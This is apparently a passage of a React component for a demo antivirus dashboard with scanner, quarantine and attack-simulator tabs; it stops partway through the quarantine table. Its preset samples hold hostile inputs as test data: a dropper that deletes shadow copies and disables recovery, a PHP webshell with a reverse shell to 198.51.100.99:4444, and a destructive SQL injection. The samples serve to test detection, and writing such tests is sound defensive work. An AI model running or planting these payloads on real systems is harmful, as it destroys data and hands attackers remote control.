import React, { useState, useEffect, useRef } from 'react';
import {
  ShieldCheck,
  ShieldAlert,
  Biohazard,
  Upload,
  FileCode,
  Search,
  CheckCircle2,
  AlertTriangle,
  Flame,
  Trash2,
  RotateCcw,
  Sparkles,
  Lock,
  Terminal,
  Activity,
  Cpu,
  Layers,
  FileCheck,
  Zap,
  Info,
  ExternalLink,
  Shield,
  Eye,
  RefreshCw,
} from 'lucide-react';
import {
  MalwareThreatRecord,
  QuarantineItem,
  HackerDefenseEvent,
  AntivirusEngineStats,
  SecurityHardeningAudit,
} from '../ml/types.ts';

interface AntiVirusViewProps {
  isAdmin?: boolean;
  onRequireAdmin?: () => void;
}

export const AntiVirusView: React.FC<AntiVirusViewProps> = ({
  isAdmin = false,
  onRequireAdmin,
}) => {
  const [activeSubTab, setActiveSubTab] = useState<'scanner' | 'quarantine' | 'waf' | 'sandbox' | 'hardening'>('scanner');

  // Stats & Engine state
  const [stats, setStats] = useState<AntivirusEngineStats | null>(null);
  const [threats, setThreats] = useState<MalwareThreatRecord[]>([]);
  const [quarantineItems, setQuarantineItems] = useState<QuarantineItem[]>([]);
  const [hackerEvents, setHackerEvents] = useState<HackerDefenseEvent[]>([]);
  const [hardeningAudit, setHardeningAudit] = useState<SecurityHardeningAudit | null>(null);
  const [isLoading, setIsLoading] = useState(false);

  // Scanner state
  const [scanPayload, setScanPayload] = useState('');
  const [scanFileName, setScanFileName] = useState('custom_sample.sh');
  const [isScanning, setIsScanning] = useState(false);
  const [scanResult, setScanResult] = useState<any | null>(null);
  const [selectedFile, setSelectedFile] = useState<File | null>(null);
  const fileInputRef = useRef<HTMLInputElement>(null);

  // System Scan state
  const [systemScanActive, setSystemScanActive] = useState(false);
  const [systemScanProgress, setSystemScanProgress] = useState(0);
  const [systemScanType, setSystemScanType] = useState<'QUICK' | 'FULL_SYSTEM' | 'MEMORY_PROCESS'>('QUICK');
  const [lastScanResult, setLastScanResult] = useState<any | null>(null);

  // Status message
  const [actionMessage, setActionMessage] = useState<{ type: 'success' | 'error'; text: string } | null>(null);

  // Fetch initial AV data
  const fetchAvData = async () => {
    try {
      const [statsRes, threatsRes, qRes, hckRes, auditRes] = await Promise.all([
        fetch('/api/antivirus/status').then((r) => r.json()).catch(() => null),
        fetch('/api/antivirus/threats').then((r) => r.json()).catch(() => []),
        fetch('/api/antivirus/quarantine').then((r) => r.json()).catch(() => []),
        fetch('/api/antivirus/hacker-events').then((r) => r.json()).catch(() => []),
        fetch('/api/antivirus/hardening-audit').then((r) => r.json()).catch(() => null),
      ]);

      if (statsRes) setStats(statsRes);
      if (Array.isArray(threatsRes)) setThreats(threatsRes);
      if (Array.isArray(qRes)) setQuarantineItems(qRes);
      if (Array.isArray(hckRes)) setHackerEvents(hckRes);
      if (auditRes) setHardeningAudit(auditRes);
    } catch (err) {
      console.error('Error loading AV data:', err);
    }
  };

  useEffect(() => {
    fetchAvData();
    const interval = setInterval(fetchAvData, 5000);
    return () => clearInterval(interval);
  }, []);

  // Handle Scan Submit
  const handleScan = async (e?: React.FormEvent) => {
    if (e) e.preventDefault();
    setIsScanning(true);
    setScanResult(null);
    setActionMessage(null);

    try {
      let res: Response;
      if (selectedFile) {
        const formData = new FormData();
        formData.append('file', selectedFile);
        res = await fetch('/api/antivirus/scan-file', {
          method: 'POST',
          body: formData,
        });
      } else {
        if (!scanPayload.trim()) {
          setActionMessage({ type: 'error', text: 'Please enter a code payload or choose a file to scan.' });
          setIsScanning(false);
          return;
        }
        res = await fetch('/api/antivirus/scan-file', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            content: scanPayload,
            fileName: scanFileName,
          }),
        });
      }

      const data = await res.json();
      setScanResult(data);
      fetchAvData();
    } catch (err: any) {
      setActionMessage({ type: 'error', text: err.message || 'Scan request failed.' });
    } finally {
      setIsScanning(false);
    }
  };

  // Run System-Wide Scan
  const handleRunSystemScan = async (type: 'QUICK' | 'FULL_SYSTEM' | 'MEMORY_PROCESS') => {
    setSystemScanType(type);
    setSystemScanActive(true);
    setSystemScanProgress(10);
    setLastScanResult(null);

    const progressTimer = setInterval(() => {
      setSystemScanProgress((p) => {
        if (p >= 90) return p;
        return p + 15;
      });
    }, 250);

    try {
      const res = await fetch('/api/antivirus/scan-system', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ type }),
      });
      const data = await res.json();
      clearInterval(progressTimer);
      setSystemScanProgress(100);
      setTimeout(() => {
        setSystemScanActive(false);
        setLastScanResult(data);
        fetchAvData();
      }, 400);
    } catch (err: any) {
      clearInterval(progressTimer);
      setSystemScanActive(false);
      setActionMessage({ type: 'error', text: 'System scan error: ' + err.message });
    }
  };

  // Shred Quarantine Item
  const handleShredItem = async (id: string) => {
    if (!isAdmin) {
      if (onRequireAdmin) onRequireAdmin();
      setActionMessage({ type: 'error', text: 'Administrator login required for cryptographic shredding.' });
      return;
    }

    try {
      const res = await fetch('/api/antivirus/quarantine/shred', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        credentials: 'include',
        body: JSON.stringify({ id }),
      });
      const data = await res.json();
      if (data.success) {
        setActionMessage({ type: 'success', text: data.message });
        fetchAvData();
      }
    } catch (err: any) {
      setActionMessage({ type: 'error', text: err.message });
    }
  };

  // Restore Quarantine Item
  const handleRestoreItem = async (id: string) => {
    if (!isAdmin) {
      if (onRequireAdmin) onRequireAdmin();
      setActionMessage({ type: 'error', text: 'Administrator login required to restore quarantined files.' });
      return;
    }

    try {
      const res = await fetch('/api/antivirus/quarantine/restore', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        credentials: 'include',
        body: JSON.stringify({ id }),
      });
      const data = await res.json();
      if (data.success) {
        setActionMessage({ type: 'success', text: data.message });
        fetchAvData();
      }
    } catch (err: any) {
      setActionMessage({ type: 'error', text: err.message });
    }
  };

  // Simulate Attack in Sandbox
  const handleSimulateAttack = async (type: string) => {
    try {
      setIsLoading(true);
      const res = await fetch('/api/antivirus/simulate-attack', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ type }),
      });
      const data = await res.json();
      if (data.success) {
        setActionMessage({
          type: 'success',
          text: `Simulated ${type} attack successfully executed and instantly neutralized by Sentinel Shield!`,
        });
        fetchAvData();
      }
    } catch (err: any) {
      setActionMessage({ type: 'error', text: err.message });
    } finally {
      setIsLoading(false);
    }
  };

  // Preset demo samples
  const loadPreset = (preset: 'eicar' | 'ransomware' | 'webshell' | 'sqli' | 'clean') => {
    setSelectedFile(null);
    if (fileInputRef.current) fileInputRef.current.value = '';

    if (preset === 'eicar') {
      setScanFileName('eicar_verification.com');
      setScanPayload('X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*');
    } else if (preset === 'ransomware') {
      setScanFileName('lockbit3_dropper.ps1');
      setScanPayload(
        '# LockBit 3.0 Ransomware Dropper Simulation\n' +
        'powershell.exe -ExecutionPolicy Bypass -NoProfile -W Hidden -Enc VABhAHMAawBzAGMAaABlAC4AZQB4AGUA\n' +
        'vssadmin delete shadows /all /quiet\n' +
        'bcdedit /set {default} recoveryenabled No\n' +
        'WanaCrypt0r 2.0 encrypt target files with AES-256'
      );
    } else if (preset === 'webshell') {
      setScanFileName('c99_backdoor.php');
      setScanPayload(
        '<?php\n// China Chopper / c99 Webshell Payload\n' +
        '@eval(gzinflate(base64_decode($_POST["cmd"])));\n' +
        'system("/bin/bash -i >& /dev/tcp/198.51.100.99/4444 0>&1");\n?>'
      );
    } else if (preset === 'sqli') {
      setScanFileName('sqli_probe.sql');
      setScanPayload("' OR '1'='1' -- UNION SELECT null, username, password_hash FROM admin_users; DROP TABLE users;");
    } else if (preset === 'clean') {
      setScanFileName('safe_service_worker.ts');
      setScanPayload(
        '// Clean TypeScript Microservice Worker\n' +
        'export function calculateTelemetry(samples: number[]): number {\n' +
        '  return samples.reduce((acc, curr) => acc + curr, 0) / (samples.length || 1);\n' +
        '}'
      );
    }
    setScanResult(null);
  };

  return (
    <div className="space-y-6">
      {/* Top Banner & Title */}
      <div className="flex flex-col md:flex-row md:items-center justify-between gap-4 p-5 rounded-xl bg-gradient-to-r from-slate-900 via-slate-900 to-cyan-950/60 border border-slate-800 shadow-xl">
        <div className="flex items-center gap-3.5">
          <div className="w-12 h-12 rounded-xl bg-gradient-to-br from-emerald-500 via-teal-600 to-cyan-700 flex items-center justify-center shadow-lg shadow-emerald-500/25">
            <ShieldCheck className="w-7 h-7 text-slate-950" />
          </div>
          <div>
            <div className="flex items-center gap-2.5">
              <h1 className="text-xl font-bold tracking-tight text-white">
                Sentinel Anti-Virus & Advanced Hacker Shield
              </h1>
              <span className="px-2 py-0.5 rounded text-[11px] font-mono font-semibold bg-emerald-950 border border-emerald-500/40 text-emerald-300">
                ACTIVE SHIELD
              </span>
            </div>
            <p className="text-xs text-slate-400 mt-0.5">
              Multi-Engine Heuristic Anti-Malware, Shannon Entropy Analyzer, WAF Exploit Shield & Honeypots
            </p>
          </div>
        </div>

        {/* Global Quick Scan Controls */}
        <div className="flex items-center gap-2">
          <button
            onClick={() => handleRunSystemScan('QUICK')}
            disabled={systemScanActive}
            className="flex items-center gap-1.5 px-3 py-1.5 text-xs font-semibold text-slate-200 bg-slate-800 hover:bg-slate-700 border border-slate-700 rounded-lg transition-colors cursor-pointer disabled:opacity-50"
          >
            <Zap className="w-3.5 h-3.5 text-amber-400" />
            <span>Quick Scan</span>
          </button>
          <button
            onClick={() => handleRunSystemScan('FULL_SYSTEM')}
            disabled={systemScanActive}
            className="flex items-center gap-1.5 px-3 py-1.5 text-xs font-semibold text-white bg-cyan-700 hover:bg-cyan-600 border border-cyan-500/40 rounded-lg transition-colors cursor-pointer disabled:opacity-50"
          >
            <Layers className="w-3.5 h-3.5 text-cyan-300" />
            <span>Deep System Scan</span>
          </button>
          <button
            onClick={() => handleRunSystemScan('MEMORY_PROCESS')}
            disabled={systemScanActive}
            className="flex items-center gap-1.5 px-3 py-1.5 text-xs font-semibold text-emerald-300 bg-emerald-950/80 hover:bg-emerald-900 border border-emerald-500/40 rounded-lg transition-colors cursor-pointer disabled:opacity-50"
          >
            <Cpu className="w-3.5 h-3.5 text-emerald-400" />
            <span>Memory Watchdog</span>
          </button>
        </div>
      </div>

      {/* Progress Bar for System Scans */}
      {systemScanActive && (
        <div className="p-4 rounded-xl bg-slate-900 border border-cyan-500/40 animate-pulse space-y-2">
          <div className="flex justify-between items-center text-xs">
            <span className="font-semibold text-cyan-300 flex items-center gap-2">
              <RefreshCw className="w-3.5 h-3.5 animate-spin" />
              Executing {systemScanType} Scan across virtual filesystem & memory spaces...
            </span>
            <span className="font-mono text-cyan-400">{systemScanProgress}%</span>
          </div>
          <div className="w-full h-2 rounded-full bg-slate-800 overflow-hidden">
            <div
              className="h-full bg-gradient-to-r from-cyan-500 to-emerald-400 transition-all duration-300"
              style={{ width: `${systemScanProgress}%` }}
            />
          </div>
        </div>
      )}

      {/* Scan Completed Alert */}
      {lastScanResult && !systemScanActive && (
        <div className="p-4 rounded-xl bg-slate-900 border border-emerald-500/40 flex items-center justify-between text-xs">
          <div className="flex items-center gap-3">
            <CheckCircle2 className="w-5 h-5 text-emerald-400" />
            <div>
              <div className="font-semibold text-emerald-300">
                {lastScanResult.scanType} Scan Completed Successfully
              </div>
              <div className="text-slate-400 text-[11px] font-mono">
                Scanned {lastScanResult.filesScanned} objects in {lastScanResult.durationMs}ms. Memory Integrity Score:{' '}
                {(lastScanResult.memoryIntegrityScore * 100).toFixed(0)}%. Zero active rootkits found.
              </div>
            </div>
          </div>
          <button
            onClick={() => setLastScanResult(null)}
            className="text-slate-500 hover:text-slate-300 text-xs"
          >
            Dismiss
          </button>
        </div>
      )}

      {/* Action Notification Message */}
      {actionMessage && (
        <div
          className={`p-3 rounded-lg border text-xs flex items-center justify-between ${
            actionMessage.type === 'success'
              ? 'bg-emerald-950/70 border-emerald-500/40 text-emerald-300'
              : 'bg-rose-950/70 border-rose-500/40 text-rose-300'
          }`}
        >
          <div className="flex items-center gap-2">
            {actionMessage.type === 'success' ? (
              <CheckCircle2 className="w-4 h-4 shrink-0 text-emerald-400" />
            ) : (
              <AlertTriangle className="w-4 h-4 shrink-0 text-rose-400" />
            )}
            <span>{actionMessage.text}</span>
          </div>
          <button onClick={() => setActionMessage(null)} className="text-slate-400 hover:text-white">
            &times;
          </button>
        </div>
      )}

      {/* Real-Time Defense Metrics Grid */}
      <div className="grid grid-cols-2 md:grid-cols-5 gap-3.5">
        <div className="p-4 rounded-xl bg-slate-900/80 border border-slate-800">
          <div className="text-[11px] font-medium text-slate-400 flex items-center gap-1.5">
            <ShieldCheck className="w-3.5 h-3.5 text-emerald-400" />
            Real-Time Shield
          </div>
          <div className="text-lg font-bold text-emerald-400 font-mono mt-1">
            {stats?.realtimeShieldActive ? 'PROTECTING' : 'DISABLED'}
          </div>
          <div className="text-[10px] text-slate-500 mt-0.5">Kernel & File Watchdog</div>
        </div>

        <div className="p-4 rounded-xl bg-slate-900/80 border border-slate-800">
          <div className="text-[11px] font-medium text-slate-400 flex items-center gap-1.5">
            <Biohazard className="w-3.5 h-3.5 text-rose-400" />
            Quarantine Vault
          </div>
          <div className="text-lg font-bold text-rose-400 font-mono mt-1">
            {quarantineItems.filter((q) => q.status === 'ISOLATED').length} Threats
          </div>
          <div className="text-[10px] text-slate-500 mt-0.5">Air-Gapped & Encrypted</div>
        </div>

        <div className="p-4 rounded-xl bg-slate-900/80 border border-slate-800">
          <div className="text-[11px] font-medium text-slate-400 flex items-center gap-1.5">
            <Flame className="w-3.5 h-3.5 text-cyan-400" />
            WAF Exploit Intercepts
          </div>
          <div className="text-lg font-bold text-cyan-400 font-mono mt-1">
            {hackerEvents.length} Blocked
          </div>
          <div className="text-[10px] text-slate-500 mt-0.5">SQLi / RCE / Traversal</div>
        </div>

        <div className="p-4 rounded-xl bg-slate-900/80 border border-slate-800">
          <div className="text-[11px] font-medium text-slate-400 flex items-center gap-1.5">
            <Layers className="w-3.5 h-3.5 text-indigo-400" />
            Virus Definitions
          </div>
          <div className="text-lg font-bold text-indigo-400 font-mono mt-1">
            {stats?.signaturesCount || 5420} Hashes
          </div>
          <div className="text-[10px] text-slate-500 mt-0.5">SHA-256 Threat Intel</div>
        </div>

        <div className="p-4 rounded-xl bg-slate-900/80 border border-slate-800">
          <div className="text-[11px] font-medium text-slate-400 flex items-center gap-1.5">
            <Shield className="w-3.5 h-3.5 text-amber-400" />
            Security Posture
          </div>
          <div className="text-lg font-bold text-amber-400 font-mono mt-1">
            {hardeningAudit ? `${hardeningAudit.score}% (${hardeningAudit.grade})` : '98% (A+)'}
          </div>
          <div className="text-[10px] text-slate-500 mt-0.5">CIS Benchmark Index</div>
        </div>
      </div>

      {/* Sub-Tab Navigation */}
      <div className="flex items-center gap-2 border-b border-slate-800 pb-2">
        <button
          onClick={() => setActiveSubTab('scanner')}
          className={`flex items-center gap-2 px-3 py-1.5 text-xs font-semibold rounded-lg transition-colors cursor-pointer ${
            activeSubTab === 'scanner'
              ? 'bg-cyan-950 text-cyan-300 border border-cyan-500/40'
              : 'text-slate-400 hover:text-slate-200 hover:bg-slate-800/60'
          }`}
        >
          <Search className="w-3.5 h-3.5" />
          File & Payload Scanner
        </button>

        <button
          onClick={() => setActiveSubTab('quarantine')}
          className={`flex items-center gap-2 px-3 py-1.5 text-xs font-semibold rounded-lg transition-colors cursor-pointer ${
            activeSubTab === 'quarantine'
              ? 'bg-cyan-950 text-cyan-300 border border-cyan-500/40'
              : 'text-slate-400 hover:text-slate-200 hover:bg-slate-800/60'
          }`}
        >
          <Biohazard className="w-3.5 h-3.5 text-rose-400" />
          Quarantine Vault ({quarantineItems.filter((q) => q.status === 'ISOLATED').length})
        </button>

        <button
          onClick={() => setActiveSubTab('waf')}
          className={`flex items-center gap-2 px-3 py-1.5 text-xs font-semibold rounded-lg transition-colors cursor-pointer ${
            activeSubTab === 'waf'
              ? 'bg-cyan-950 text-cyan-300 border border-cyan-500/40'
              : 'text-slate-400 hover:text-slate-200 hover:bg-slate-800/60'
          }`}
        >
          <Flame className="w-3.5 h-3.5 text-cyan-400" />
          Hacker WAF & Honeypots ({hackerEvents.length})
        </button>

        <button
          onClick={() => setActiveSubTab('sandbox')}
          className={`flex items-center gap-2 px-3 py-1.5 text-xs font-semibold rounded-lg transition-colors cursor-pointer ${
            activeSubTab === 'sandbox'
              ? 'bg-cyan-950 text-cyan-300 border border-cyan-500/40'
              : 'text-slate-400 hover:text-slate-200 hover:bg-slate-800/60'
          }`}
        >
          <Terminal className="w-3.5 h-3.5 text-amber-400" />
          Attack Simulator Sandbox
        </button>

        <button
          onClick={() => setActiveSubTab('hardening')}
          className={`flex items-center gap-2 px-3 py-1.5 text-xs font-semibold rounded-lg transition-colors cursor-pointer ${
            activeSubTab === 'hardening'
              ? 'bg-cyan-950 text-cyan-300 border border-cyan-500/40'
              : 'text-slate-400 hover:text-slate-200 hover:bg-slate-800/60'
          }`}
        >
          <Shield className="w-3.5 h-3.5 text-emerald-400" />
          Security Hardening & CIS Audit
        </button>
      </div>

      {/* ============================================================== */}
      {/* SUBTAB 1: FILE & PAYLOAD SCANNER */}
      {/* ============================================================== */}
      {activeSubTab === 'scanner' && (
        <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
          {/* Left Column: Input Payload & Presets */}
          <div className="lg:col-span-7 space-y-4">
            <div className="p-5 rounded-xl bg-slate-900/90 border border-slate-800 space-y-4">
              <div className="flex items-center justify-between">
                <h3 className="text-sm font-semibold text-white flex items-center gap-2">
                  <FileCode className="w-4 h-4 text-cyan-400" />
                  Payload & Binary Inspector
                </h3>
                <span className="text-xs text-slate-400 font-mono">
                  Entropy & Hash Engine
                </span>
              </div>

              {/* Demo Presets Chips */}
              <div>
                <div className="text-xs text-slate-400 mb-1.5 font-medium flex items-center gap-1.5">
                  <Sparkles className="w-3.5 h-3.5 text-amber-400" />
                  Load Cyber Test Attack Samples:
                </div>
                <div className="flex flex-wrap gap-2">
                  <button
                    type="button"
                    onClick={() => loadPreset('eicar')}
                    className="px-2.5 py-1 text-xs font-mono font-medium text-slate-300 hover:text-white bg-slate-800 hover:bg-slate-700 border border-slate-700 rounded transition-colors"
                  >
                    EICAR Test String
                  </button>
                  <button
                    type="button"
                    onClick={() => loadPreset('ransomware')}
                    className="px-2.5 py-1 text-xs font-mono font-medium text-rose-300 hover:text-white bg-rose-950/60 hover:bg-rose-900 border border-rose-500/30 rounded transition-colors"
                  >
                    WannaCry / LockBit
                  </button>
                  <button
                    type="button"
                    onClick={() => loadPreset('webshell')}
                    className="px-2.5 py-1 text-xs font-mono font-medium text-amber-300 hover:text-white bg-amber-950/60 hover:bg-amber-900 border border-amber-500/30 rounded transition-colors"
                  >
                    PHP Webshell / Backdoor
                  </button>
                  <button
                    type="button"
                    onClick={() => loadPreset('sqli')}
                    className="px-2.5 py-1 text-xs font-mono font-medium text-cyan-300 hover:text-white bg-cyan-950/60 hover:bg-cyan-900 border border-cyan-500/30 rounded transition-colors"
                  >
                    SQL Injection Probe
                  </button>
                  <button
                    type="button"
                    onClick={() => loadPreset('clean')}
                    className="px-2.5 py-1 text-xs font-mono font-medium text-emerald-300 hover:text-white bg-emerald-950/60 hover:bg-emerald-900 border border-emerald-500/30 rounded transition-colors"
                  >
                    Verified Clean Code
                  </button>
                </div>
              </div>

              {/* File Upload Zone */}
              <div className="p-3.5 rounded-lg border-2 border-dashed border-slate-700/80 bg-slate-950/40 hover:bg-slate-950/70 transition-colors flex items-center justify-between">
                <div className="flex items-center gap-3">
                  <Upload className="w-5 h-5 text-cyan-400" />
                  <div>
                    <div className="text-xs font-semibold text-slate-200">
                      {selectedFile ? selectedFile.name : 'Upload Real Binary or Script to Scan'}
                    </div>
                    <div className="text-[11px] text-slate-400 font-mono">
                      {selectedFile
                        ? `${(selectedFile.size / 1024).toFixed(1)} KB - Ready for multi-engine inspection`
                        : 'Supports .exe, .sh, .php, .js, .py, .pdf, .bin up to 25MB'}
                    </div>
                  </div>
                </div>
                <input
                  type="file"
                  ref={fileInputRef}
                  onChange={(e) => {
                    if (e.target.files && e.target.files[0]) {
                      setSelectedFile(e.target.files[0]);
                      setScanFileName(e.target.files[0].name);
                      setScanPayload('');
                    }
                  }}
                  className="hidden"
                />
                <button
                  type="button"
                  onClick={() => fileInputRef.current?.click()}
                  className="px-3 py-1.5 text-xs font-medium text-cyan-300 hover:text-white bg-slate-800 hover:bg-slate-700 rounded-lg border border-slate-700 transition-colors"
                >
                  {selectedFile ? 'Change File' : 'Browse File'}
                </button>
              </div>

              {/* Text Payload Editor */}
              <div>
                <div className="flex items-center justify-between mb-1.5">
                  <label className="text-xs font-medium text-slate-300">
                    File Name & Code Payload:
                  </label>
                  <input
                    type="text"
                    value={scanFileName}
                    onChange={(e) => setScanFileName(e.target.value)}
                    className="px-2 py-0.5 text-xs font-mono bg-slate-950 border border-slate-700 rounded text-cyan-300 w-48 text-right"
                  />
                </div>
                <textarea
                  rows={8}
                  value={scanPayload}
                  onChange={(e) => {
                    setScanPayload(e.target.value);
                    setSelectedFile(null);
                  }}
                  placeholder="Paste script code, hex bytes, webshell payload, or SQL statement to scan..."
                  className="w-full p-3 bg-slate-950 border border-slate-800 rounded-lg text-xs font-mono text-slate-200 placeholder-slate-600 focus:outline-none focus:border-cyan-500 resize-none"
                />
              </div>

              {/* Scan Action */}
              <div className="flex items-center justify-between pt-1">
                <span className="text-[11px] text-slate-500 font-mono">
                  Engine: SHA-256 Hash + Shannon Entropy + Heuristics
                </span>
                <button
                  onClick={handleScan}
                  disabled={isScanning}
                  className="px-5 py-2 text-xs font-bold text-slate-950 bg-gradient-to-r from-cyan-400 to-blue-500 hover:from-cyan-300 hover:to-blue-400 rounded-lg shadow-lg shadow-cyan-500/20 transition-all cursor-pointer disabled:opacity-50 flex items-center gap-2"
                >
                  {isScanning ? (
                    <>
                      <RefreshCw className="w-3.5 h-3.5 animate-spin" />
                      Scanning Payload...
                    </>
                  ) : (
                    <>
                      <Search className="w-3.5 h-3.5" />
                      Scan with Anti-Virus Engine
                    </>
                  )}
                </button>
              </div>
            </div>
          </div>

          {/* Right Column: Scan Verdict & Forensics Card */}
          <div className="lg:col-span-5 space-y-4">
            <div className="p-5 rounded-xl bg-slate-900/90 border border-slate-800 space-y-4 min-h-[460px] flex flex-col justify-between">
              <div>
                <div className="flex items-center justify-between border-b border-slate-800 pb-3">
                  <h3 className="text-sm font-semibold text-white flex items-center gap-2">
                    <FileCheck className="w-4 h-4 text-emerald-400" />
                    Inspection Verdict & Forensics
                  </h3>
                  <span className="text-xs text-slate-400 font-mono">Real-Time</span>
                </div>

                {!scanResult && !isScanning && (
                  <div className="flex flex-col items-center justify-center py-16 text-center space-y-3">
                    <div className="w-12 h-12 rounded-full bg-slate-800 flex items-center justify-center text-slate-500">
                      <Search className="w-6 h-6" />
                    </div>
                    <p className="text-xs text-slate-400 max-w-xs">
                      Select a sample payload or upload a file and click <span className="text-cyan-300">"Scan with Anti-Virus Engine"</span> to analyze cryptographic hashes and Shannon entropy.
                    </p>
                  </div>
                )}

                {isScanning && (
                  <div className="flex flex-col items-center justify-center py-16 text-center space-y-3">
                    <RefreshCw className="w-8 h-8 text-cyan-400 animate-spin" />
                    <p className="text-xs text-cyan-300 font-mono">
                      Computing SHA-256 hash & calculating Shannon entropy...
                    </p>
                  </div>
                )}

                {scanResult && !isScanning && (
                  <div className="mt-4 space-y-4 animate-in fade-in duration-200">
                    {/* Verdict Banner */}
                    <div
                      className={`p-3.5 rounded-lg border flex items-center gap-3 ${
                        scanResult.isClean
                          ? 'bg-emerald-950/70 border-emerald-500/40 text-emerald-300'
                          : 'bg-rose-950/80 border-rose-500/50 text-rose-300'
                      }`}
                    >
                      {scanResult.isClean ? (
                        <CheckCircle2 className="w-6 h-6 text-emerald-400 shrink-0" />
                      ) : (
                        <ShieldAlert className="w-6 h-6 text-rose-400 shrink-0" />
                      )}
                      <div>
                        <div className="font-bold text-sm">
                          {scanResult.isClean ? 'FILE IS VERIFIED CLEAN' : 'MALWARE THREAT IDENTIFIED'}
                        </div>
                        <div className="text-[11px] opacity-90">
                          {scanResult.isClean
                            ? 'No known signatures or malicious heuristics detected.'
                            : `${scanResult.threat?.threatName} (${scanResult.threat?.threatCategory})`}
                        </div>
                      </div>
                    </div>

                    {/* Threat Details */}
                    {scanResult.threat && (
                      <div className="p-3 bg-slate-950 rounded-lg border border-slate-800 space-y-2 text-xs">
                        <div className="flex justify-between">
                          <span className="text-slate-400">Severity Level:</span>
                          <span
                            className={`font-bold font-mono ${
                              scanResult.threat.severity === 'CRITICAL'
                                ? 'text-rose-400'
                                : scanResult.threat.severity === 'HIGH'
                                ? 'text-orange-400'
                                : 'text-amber-400'
                            }`}
                          >
                            {scanResult.threat.severity}
                          </span>
                        </div>
                        <div className="flex justify-between">
                          <span className="text-slate-400">Detection Engine:</span>
                          <span className="font-mono text-cyan-300">
                            {scanResult.threat.detectionEngine}
                          </span>
                        </div>
                        <div className="flex justify-between">
                          <span className="text-slate-400">Status:</span>
                          <span className="font-mono text-emerald-400">
                            {scanResult.threat.status} (VAULT ISOLATION)
                          </span>
                        </div>
                        {scanResult.threat.matchedPatterns?.length > 0 && (
                          <div className="pt-1 border-t border-slate-800">
                            <span className="text-slate-400 text-[11px]">Matched Heuristics:</span>
                            <ul className="list-disc list-inside text-[11px] text-amber-300 font-mono mt-1 space-y-0.5">
                              {scanResult.threat.matchedPatterns.map((p: string, idx: number) => (
                                <li key={idx}>{p}</li>
                              ))}
                            </ul>
                          </div>
                        )}
                      </div>
                    )}

                    {/* Shannon Entropy Gauge */}
                    <div className="p-3 bg-slate-950 rounded-lg border border-slate-800 space-y-1.5">
                      <div className="flex justify-between text-xs">
                        <span className="text-slate-400 flex items-center gap-1">
                          Shannon Entropy:
                          <span className="text-[10px] text-slate-500">(0.0 - 8.0)</span>
                        </span>
                        <span
                          className={`font-mono font-bold ${
                            scanResult.entropy > 7.2 ? 'text-rose-400' : 'text-cyan-400'
                          }`}
                        >
                          {scanResult.entropy} / 8.000
                        </span>
                      </div>
                      <div className="w-full h-2 rounded-full bg-slate-800 overflow-hidden">
                        <div
                          className={`h-full transition-all duration-300 ${
                            scanResult.entropy > 7.2
                              ? 'bg-rose-500'
                              : scanResult.entropy > 5.5
                              ? 'bg-amber-400'
                              : 'bg-emerald-400'
                          }`}
                          style={{ width: `${Math.min(100, (scanResult.entropy / 8.0) * 100)}%` }}
                        />
                      </div>
                      <div className="text-[10px] text-slate-500 flex justify-between">
                        <span>Plaintext (Low)</span>
                        <span className={scanResult.entropy > 7.2 ? 'text-rose-400 font-semibold' : ''}>
                          Encrypted/Packed (&gt;7.2)
                        </span>
                      </div>
                    </div>

                    {/* Cryptographic Hashes */}
                    <div className="p-3 bg-slate-950 rounded-lg border border-slate-800 space-y-2 text-xs">
                      <div>
                        <div className="text-[10px] text-slate-500 font-mono">SHA-256 Fingerprint:</div>
                        <div className="font-mono text-[11px] text-cyan-300 break-all select-all">
                          {scanResult.hashSha256}
                        </div>
                      </div>
                      <div>
                        <div className="text-[10px] text-slate-500 font-mono">MD5 Fingerprint:</div>
                        <div className="font-mono text-[11px] text-slate-400 break-all select-all">
                          {scanResult.hashMd5}
                        </div>
                      </div>
                    </div>
                  </div>
                )}
              </div>

              {scanResult && !scanResult.isClean && (
                <div className="pt-3 border-t border-slate-800 flex justify-end gap-2">
                  <button
                    onClick={() => setActiveSubTab('quarantine')}
                    className="px-3 py-1.5 text-xs font-semibold text-white bg-rose-700 hover:bg-rose-600 rounded-lg transition-colors cursor-pointer flex items-center gap-1.5"
                  >
                    <Biohazard className="w-3.5 h-3.5" />
                    View in Quarantine Vault
                  </button>
                </div>
              )}
            </div>
          </div>
        </div>
      )}

      {/* ============================================================== */}
      {/* SUBTAB 2: QUARANTINE VAULT */}
      {/* ============================================================== */}
      {activeSubTab === 'quarantine' && (
        <div className="space-y-4">
          <div className="flex items-center justify-between p-4 rounded-xl bg-slate-900 border border-slate-800">
            <div>
              <h3 className="text-sm font-bold text-white flex items-center gap-2">
                <Biohazard className="w-4 h-4 text-rose-400" />
                Air-Gapped Quarantine Vault
              </h3>
              <p className="text-xs text-slate-400">
                Malicious files isolated in zero-privilege encrypted ISO containers.
              </p>
            </div>
            <div className="flex items-center gap-2 text-xs">
              <span className="font-mono px-2 py-1 bg-slate-800 rounded text-slate-300">
                {quarantineItems.length} Total Isolated Objects
              </span>
            </div>
          </div>

          <div className="overflow-x-auto rounded-xl border border-slate-800 bg-slate-900/90">
            <table className="w-full text-left text-xs">
              <thead className="bg-slate-950/80 border-b border-slate-800 text-slate-400 font-mono">
                <tr>
                  <th className="p-3">Quarantine ID</th>
                  <th className="p-3">Original File</th>
                  <th className="p-3">Threat Classification</th>
                  <th className="p-3">Severity</th>
                  <th className="p-3">Quarantine Time</th>
                  <th className="p-3">Status</th>
                  <th className="p-3 text-right">Administrative Action</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-slate-800/60 font-sans">
                {quarantineItems.length === 0 ? (
                  <tr>
                    <td colSpan={7} className="p-8 text-center text-slate-500 text-xs">
                      Quarantine vault is empty. No active quarantined threats.
                    </td>
                  </tr>
                ) : (
                  quarantineItems.map((item) => (
                    <tr key={item.id} className="hover:bg-slate-800/40 transition-colors">
                      <td className="p-3 font-mono text-cyan-400 font-medium">{item.id}</td>
                      <td className="p-3 font-mono text-white max-w-[200px] truncate" title={item.originalFileName}>
                        {item.originalFileName}
                      </td>
                      <td className="p-3">
                        <div className="font-semibold text-rose-300">{item.threatName}</div>
